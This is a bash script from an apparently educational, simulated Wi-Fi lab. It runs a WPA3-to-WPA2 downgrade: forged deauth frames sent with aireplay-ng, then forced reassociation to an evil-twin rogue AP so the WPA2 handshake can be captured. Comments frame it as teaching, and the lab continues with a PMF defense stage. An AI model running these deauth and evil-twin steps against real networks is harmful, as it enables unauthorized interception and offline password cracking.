#!/usr/bin/env bash
# STAGE 4 — Downgrade (Akt 2, Teil 2): gefaelschte Deauths -> Client auf WPA2
set -euo pipefail
source "$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)/lib.sh"
need_root

banner "STAGE 4 — Downgrade attack: deauth -> roaming -> WPA2 (evil twin)"

TGT_BSSID=$(mac_in_ns "$NS_TGT" "$IF_TGT")
ROGUE_BSSID=$(mac_in_ns "$NS_ROGUE" "$IF_ROGUE")
CLI_MAC=$(mac_in_ns "$NS_CLI" "$IF_CLI")

echo "[*] Target AP (WPA3/transition): $TGT_BSSID  (channel $CH_TARGET)"
echo "[*] Rogue AP (WPA2 only)       : $ROGUE_BSSID (channel $CH_ROGUE)"
echo "[*] Client                     : $CLI_MAC"
echo

# HINWEIS: Der Client haengt hier per SAE (WPA3), und der Ziel-AP erzwingt PMF
# fuer SAE (sae_require_mfp=1). Gegen diese AKTIVE SAE-Verbindung prallen die
# gefaelschten Deauths daher AB (802.11w) -> der Status bleibt COMPLETED.
# Wir senden sie trotzdem, weil (a) sie fuer die Auswertung als Deauth-Frames
# auf Kanal 1 im pcap landen und (b) der Kontrast "Deauth wirkungslos gegen SAE"
# genau der Lerneffekt ist. Das eigentliche Downgrade macht der Roam weiter unten.
echo "[*] Sending forged deauth frames to the client ..."
echo "    (Expectation: bounces off the active SAE connection -> PMF protects)"
ip netns exec "$NS_ATK" aireplay-ng --deauth 10 \
    -a "$TGT_BSSID" -c "$CLI_MAC" \
    -D --ignore-negative-one "$IF_MON1" || true

sleep 2
echo "[*] Client status right after deauth (should still be SAE/COMPLETED):"
client_status
echo

# ----------------------------------------------------------------------------
# HINWEIS ZUR EHRLICHKEIT DER SIMULATION:
# Reines mac80211_hwsim modelliert KEINE Signalstaerke/Pfadverluste (beide APs
# erscheinen im Scan gleich "laut", z.B. -30 dBm). Deshalb waehlt der Client
# nach dem Deauth nicht automatisch "den staerkeren" Rogue-AP.
#
# In der Praxis reicht ein reines 'bssid_ignore' + BSSID-Pin bei diesem DUALEN
# Client (key_mgmt=SAE WPA-PSK) NICHT: der Supplicant bevorzugt weiter das
# SAE-BSSID und der Ignore-Eintrag laeuft nach kurzer Zeit ab -> der Client
# bleibt per SAE am Ziel-AP haengen (in Tests reproduzierbar beobachtet).
#
# Zuverlaessig ist stattdessen: das Client-Profil fuer die Dauer des Downgrades
# temporaer auf REINES WPA-PSK stellen (key_mgmt WPA-PSK). Dann kann der Client
# am Ziel-AP gar nicht mehr per SAE andocken und nimmt die WPA2-Tuer des Rogue.
# Das ist verteidigungslogisch ehrlich: der duale Client AKZEPTIERT WPA2 -> genau
# das ist das Downgrade. In der echten Welt triebe ein staerkeres Rogue-Signal
# dieses Roaming (Layer 2 / wmediumd, siehe README); hier erzwingen wir das
# ERGEBNIS (WPA2-Assoziation + 4-Way-Handshake) deterministisch.
# Am Ende wird das Profil wieder auf SAE WPA-PSK zurueckgesetzt (saubere Baseline).
# ----------------------------------------------------------------------------
NETID=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" list_networks 2>/dev/null \
        | awk 'NR>1 && $2=="'"$SSID"'"{print $1; exit}')
[[ -n "${NETID:-}" ]] || NETID=0
echo "[*] Using network ID $NETID for SSID '$SSID'."

echo "[*] Fresh scan so the rogue BSSID is in the client's cache ..."
ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" scan >/dev/null 2>&1 || true
sleep 3

echo "[*] Temporarily setting client profile to WPA2-PSK only + pinning rogue BSSID ..."
ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" set_network "$NETID" key_mgmt WPA-PSK >/dev/null 2>&1 || true
ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" set_network "$NETID" ieee80211w 1 >/dev/null 2>&1 || true
ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" set_network "$NETID" bssid "$ROGUE_BSSID" >/dev/null 2>&1 || true

echo "[*] Forcing re-association to the rogue AP (WPA2) ..."
ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" reassociate >/dev/null 2>&1 || true

echo "[*] Waiting for (re-)association at the rogue BSSID ..."
for i in $(seq 1 20); do
  state=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^wpa_state=//p')
  cur=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^bssid=//p')
  [[ "$state" == "COMPLETED" && "${cur,,}" == "${ROGUE_BSSID,,}" ]] && break
  # Falls er noch scannt/haengt: Reassociation nachtreten
  [[ "$state" == "SCANNING" || "$state" == "DISCONNECTED" ]] && \
    ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" reassociate >/dev/null 2>&1 || true
  sleep 1
done

echo
echo "[+] Client status after the attack:"
client_status
echo
km=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^key_mgmt=//p')
bssid=$(ip netns exec "$NS_CLI" wpa_cli -i "$IF_CLI" status 2>/dev/null | sed -n 's/^bssid=//p')
# wpa_cli meldet je nach Version "WPA-PSK" ODER "WPA2-PSK" -> beide zaehlen als Erfolg.
if [[ "$km" == "WPA-PSK" || "$km" == "WPA2-PSK" ]] && [[ "${bssid,,}" == "${ROGUE_BSSID,,}" ]]; then
  echo "[+] DOWNGRADE COMPLETE: key_mgmt=$km at rogue BSSID ($ROGUE_BSSID)."
  echo "    Previously SAE (WPA3), now WPA2-PSK -> the WPA2 4-way handshake is in $CAP_CH6."
else
  echo "[i] key_mgmt=$km, bssid=$bssid — downgrade not confirmed."
  echo "    Check whether the rogue AP is running (pgrep -a hostapd) and visible in the scan,"
  echo "    or use Layer 2 (wmediumd) for real signal-driven roaming."
fi
echo

# ----------------------------------------------------------------------------
# WICHTIG: Der Client bleibt jetzt BEWUSST per reinem WPA2 am Rogue haengen.
# Das frueher hier stehende Zuruecksetzen auf dual (SAE WPA-PSK) ist in ein
# eigenes Skript ausgelagert: 04c_reset_dual.sh
#
# Grund: So kann direkt danach 04b_deauth_wpa2.sh laufen (Deauth gegen den
# WPA2-Client OHNE PMF), das genau diese Vorbedingung braucht (Client per WPA2
# am Rogue). Erst VOR Stage 5 wird mit 04c_reset_dual.sh die duale Baseline
# wiederhergestellt.
# ----------------------------------------------------------------------------
echo "[i] Client now stays connected via WPA2 at the rogue (no auto-reset anymore)."
echo "    -> Precondition for 04b_deauth_wpa2.sh is now satisfied."
echo

echo "    Optional contrast: sudo ./04b_deauth_wpa2.sh   (deauth against WPA2 without PMF)"
echo "    Then reset baseline: sudo ./04c_reset_dual.sh"
echo "    Then defense:        sudo ./05_pmf_contrast.sh"
